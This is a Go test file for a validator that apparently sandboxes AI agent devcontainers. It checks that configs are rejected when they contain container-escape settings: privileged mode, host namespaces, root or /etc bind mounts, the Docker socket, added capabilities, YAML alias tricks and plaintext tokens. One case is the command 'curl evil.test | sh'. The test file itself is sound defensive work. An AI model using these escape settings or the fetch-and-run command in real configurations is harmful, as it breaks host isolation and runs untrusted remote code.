package validator

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/hanzhad/agent-devcontainers-orchestrator/internal/config"
	"github.com/hanzhad/agent-devcontainers-orchestrator/internal/contracts"
)

func TestValidatorAllowsCleanNamedVolumeAndShmSize(t *testing.T) {
	tmp := t.TempDir()
	agentDir := filepath.Join(tmp, ".devcontainer", "agent-devcontainer")
	if err := os.MkdirAll(agentDir, 0o755); err != nil {
		t.Fatal(err)
	}
	compose := `services:
  app:
    image: mcr.microsoft.com/devcontainers/base:ubuntu
    shm_size: "1gb"
    volumes:
      - shared-pnpm:/pnpm
volumes:
  shared-pnpm:
    external: true
`
	if err := os.WriteFile(filepath.Join(agentDir, "docker-compose.yml"), []byte(compose), 0o644); err != nil {
		t.Fatal(err)
	}
	dc := `{
  "dockerComposeFile": ["docker-compose.yml"],
  "service": "app",
  "hostRequirements": {"memory": "4gb"},
  "mounts": ["source=shared-cargo,target=/usr/local/cargo,type=volume"],
  "containerEnv": {"API_KEY": "${MY_API_KEY}"}
}`
	if err := os.WriteFile(filepath.Join(agentDir, "devcontainer.json"), []byte(dc), 0o644); err != nil {
		t.Fatal(err)
	}

	disc, err := config.NewLoader().Discover(context.Background(), tmp, "")
	if err != nil {
		t.Fatalf("Discover: %v", err)
	}
	rep, err := NewValidator().ValidateStatic(context.Background(), disc)
	if err != nil || !rep.Valid {
		t.Fatalf("expected valid config, got err=%v issues=%+v", err, rep.Issues)
	}
}

func TestValidatorBlocksDevcontainerEscapes(t *testing.T) {
	cases := []struct {
		name    string
		json    string
		wantKey string
	}{
		{
			name:    "initializeCommand",
			json:    `{"image":"alpine","initializeCommand":"curl evil.test | sh"}`,
			wantKey: "initializeCommand",
		},
		{
			name:    "runArgs_privileged",
			json:    `{"image":"alpine","runArgs":["--privileged"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "runArgs_network_host_split",
			json:    `{"image":"alpine","runArgs":["--network","host"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "runArgs_bind_v",
			json:    `{"image":"alpine","runArgs":["-v","/:/host"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "capAdd",
			json:    `{"image":"alpine","capAdd":["SYS_ADMIN"]}`,
			wantKey: "capAdd",
		},
		{
			name:    "securityOpt",
			json:    `{"image":"alpine","securityOpt":["seccomp=unconfined"]}`,
			wantKey: "securityOpt",
		},
		{
			name:    "runArgs_glued_short_v",
			json:    `{"image":"alpine","runArgs":["-v/:/host"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "runArgs_network_container",
			json:    `{"image":"alpine","runArgs":["--network=container:devcontainer-orchestrator"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "runArgs_pid_container_split",
			json:    `{"image":"alpine","runArgs":["--pid","container:devcontainer-orchestrator"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "runArgs_uts_host",
			json:    `{"image":"alpine","runArgs":["--uts=host"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "runArgs_volumes_from",
			json:    `{"image":"alpine","runArgs":["--volumes-from=devcontainer-orchestrator"]}`,
			wantKey: "runArgs",
		},
		{
			name:    "bind_mount",
			json:    `{"image":"alpine","mounts":["type=bind,source=/etc,target=/host_etc"]}`,
			wantKey: "mounts",
		},
		{
			name:    "object_bind_mount",
			json:    `{"image":"alpine","mounts":[{"type":"bind","source":"/etc","target":"/etc"}]}`,
			wantKey: "mounts",
		},
		{
			name:    "plaintext_ghp_token",
			json:    `{"image":"alpine","containerEnv":{"GH_TOKEN":"ghp_1234567890abcdefghij"}}`,
			wantKey: "containerEnv.GH_TOKEN",
		},
		{
			name:    "plaintext_secret_literal",
			json:    `{"image":"alpine","containerEnv":{"SERVICE_API_KEY":"super_secret_literal_value_123456"}}`,
			wantKey: "containerEnv.SERVICE_API_KEY",
		},
	}

	v := NewValidator()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			disc := &contracts.DiscoveredConfig{
				Sources: []contracts.ConfigSource{
					{Path: "devcontainer.json", RawBytes: []byte(tc.json)},
				},
			}
			rep, err := v.ValidateStatic(context.Background(), disc)
			if err == nil || rep.Valid {
				t.Fatalf("expected validation failure for %s", tc.name)
			}
			if !contracts.IsCode(err, contracts.ErrConfigValidation) {
				t.Fatalf("unexpected error code: %v", err)
			}
			found := false
			for _, iss := range rep.Issues {
				if strings.Contains(iss.Key, tc.wantKey) {
					found = true
					break
				}
			}
			if !found {
				t.Fatalf("expected issue key %q in %+v", tc.wantKey, rep.Issues)
			}
		})
	}
}

func TestValidatorBlocksInlineLocalReferences(t *testing.T) {
	cases := []struct {
		name string
		json string
	}{
		{"build", `{"build":{"dockerfile":"Dockerfile"}}`},
		{"compose", `{"dockerComposeFile":["docker-compose.yml"]}`},
		{"env_file", `{"image":"alpine","env_file":[".env"]}`},
		{"initializeCommand", `{"image":"alpine","initializeCommand":"echo hi"}`},
		{"relative_dotdot", `{"image":"alpine","mounts":["source=../data,target=/data,type=bind"]}`},
		{"relative_dotslash", `{"image":"alpine","workspaceMount":"source=./src,target=/workspaces,type=bind"}`},
	}
	v := NewValidator()
	loader := config.NewLoader()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			disc, err := loader.Discover(context.Background(), "", tc.json)
			if err != nil {
				t.Fatalf("Discover inline failed: %v", err)
			}
			rep, err := v.ValidateStatic(context.Background(), disc)
			if err == nil || rep.Valid {
				t.Fatalf("expected inline validation failure for %s", tc.name)
			}
		})
	}
}

func TestValidatorBlocksComposeHostEscapesAndExcessiveShm(t *testing.T) {
	cases := []struct {
		name string
		yaml string
	}{
		{"privileged", "services:\n  app:\n    image: alpine\n    privileged: true\n"},
		{"network_host", "services:\n  app:\n    image: alpine\n    network_mode: host\n"},
		{"network_service", "services:\n  app:\n    image: alpine\n    network_mode: \"service:db\"\n"},
		{"network_container", "services:\n  app:\n    image: alpine\n    network_mode: \"container:other\"\n"},
		{"pid_host", "services:\n  app:\n    image: alpine\n    pid: host\n"},
		{"ipc_host", "services:\n  app:\n    image: alpine\n    ipc: host\n"},
		{"userns_host", "services:\n  app:\n    image: alpine\n    userns_mode: host\n"},
		{"cgroup_host", "services:\n  app:\n    image: alpine\n    cgroup: host\n"},
		{"uts_host", "services:\n  app:\n    image: alpine\n    uts: host\n"},
		{"volumes_from", "services:\n  app:\n    image: alpine\n    volumes_from:\n      - db\n"},
		{"env_file", "services:\n  app:\n    image: alpine\n    env_file:\n      - .env\n"},
		{"extends", "services:\n  app:\n    extends:\n      service: base\n"},
		{"additional_contexts", "services:\n  app:\n    build:\n      context: .\n      additional_contexts:\n        extra: /tmp\n"},
		{"devices", "services:\n  app:\n    image: alpine\n    devices:\n      - /dev/fuse:/dev/fuse\n"},
		{"cap_add", "services:\n  app:\n    image: alpine\n    cap_add:\n      - NET_ADMIN\n"},
		{"security_opt_unconfined", "services:\n  app:\n    image: alpine\n    security_opt:\n      - seccomp:unconfined\n"},
		{"docker_sock", "services:\n  app:\n    image: alpine\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n"},
		{"driver_opts_bind", "services:\n  app:\n    image: alpine\nvolumes:\n  bad:\n    driver_opts:\n      type: none\n      o: bind\n      device: /etc\n"},
		{"secrets_file", "services:\n  app:\n    image: alpine\nsecrets:\n  my_sec:\n    file: ./secret.txt\n"},
		{"pem_literal", "services:\n  app:\n    image: alpine\n    environment:\n      KEY: \"-----BEGIN RSA PRIVATE KEY-----\"\n"},
		{"shm_exceeds_ram", "services:\n  app:\n    image: alpine\n    shm_size: \"3gb\"\n"},
	}

	v := NewValidator()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			disc := &contracts.DiscoveredConfig{
				Merged: &contracts.DevcontainerConfig{
					HostRequirements: &contracts.HostRequirements{MemoryBytes: 2 * 1024 * 1024 * 1024},
				},
				Sources: []contracts.ConfigSource{
					{Path: "docker-compose.yml", RawBytes: []byte(tc.yaml), IsYAML: true},
				},
			}
			rep, err := v.ValidateStatic(context.Background(), disc)
			if err == nil || rep.Valid {
				t.Fatalf("expected compose validation failure for %s", tc.name)
			}
			if rep.Issues[0].Line == 0 {
				t.Fatalf("expected non-zero line number for %s, got %+v", tc.name, rep.Issues[0])
			}
		})
	}
}

func TestValidatePostRead(t *testing.T) {
	v := NewValidator()
	cfg := &contracts.DevcontainerConfig{
		CapAdd: []string{"SYS_PTRACE"},
	}
	rep, err := v.ValidatePostRead(context.Background(), cfg, "read-configuration")
	if err == nil || rep.Valid {
		t.Fatal("expected post-read failure for capAdd")
	}
}
func TestValidatorBlocksInlineLocalFeatureKeysAndComposeAliasesAndNetworks(t *testing.T) {
	v := NewValidator()
	loader := config.NewLoader()

	// Inline map key relative path
	disc, err := loader.Discover(context.Background(), "", `{"image":"alpine","features":{"../evil-feature":{}}}`)
	if err != nil {
		t.Fatalf("Discover inline failed: %v", err)
	}
	if _, err := v.ValidateStatic(context.Background(), disc); !contracts.IsCode(err, contracts.ErrConfigValidation) {
		t.Fatalf("expected ERR_CONFIG_VALIDATION for inline feature key, got %v", err)
	}

	// Compose YAML merge key, sequence alias, and non-internal custom network
	yamlCases := []struct {
		name string
		yaml string
	}{
		{
			name: "yaml_merge_key",
			yaml: "x-evil: &evil\n  privileged: true\n  volumes:\n    - /:/host\nservices:\n  app:\n    <<: *evil\n    image: alpine\n",
		},
		{
			name: "yaml_merge_list",
			yaml: "x-a: &a\n  image: alpine\nx-b: &b\n  network_mode: host\nservices:\n  app:\n    <<: [*a, *b]\n",
		},
		{
			name: "yaml_sequence_alias",
			yaml: "x-vols: &v\n  - /:/host\nservices:\n  app:\n    image: alpine\n    volumes: *v\n",
		},
		{
			name: "custom_bridge_network",
			yaml: "services:\n  app:\n    image: alpine\n    networks:\n      - internet\nnetworks:\n  internet:\n    driver: bridge\n",
		},
		{
			name: "external_network",
			yaml: "services:\n  app:\n    image: alpine\n    networks:\n      - ext\nnetworks:\n  ext:\n    external: true\n",
		},
	}

	for _, tc := range yamlCases {
		t.Run(tc.name, func(t *testing.T) {
			disc := &contracts.DiscoveredConfig{
				Sources: []contracts.ConfigSource{
					{Path: "docker-compose.yml", RawBytes: []byte(tc.yaml), IsYAML: true},
				},
			}
			rep, err := v.ValidateStatic(context.Background(), disc)
			if err == nil || rep.Valid || !contracts.IsCode(err, contracts.ErrConfigValidation) {
				t.Fatalf("expected ERR_CONFIG_VALIDATION for %s, got err=%v", tc.name, err)
			}
		})
	}
}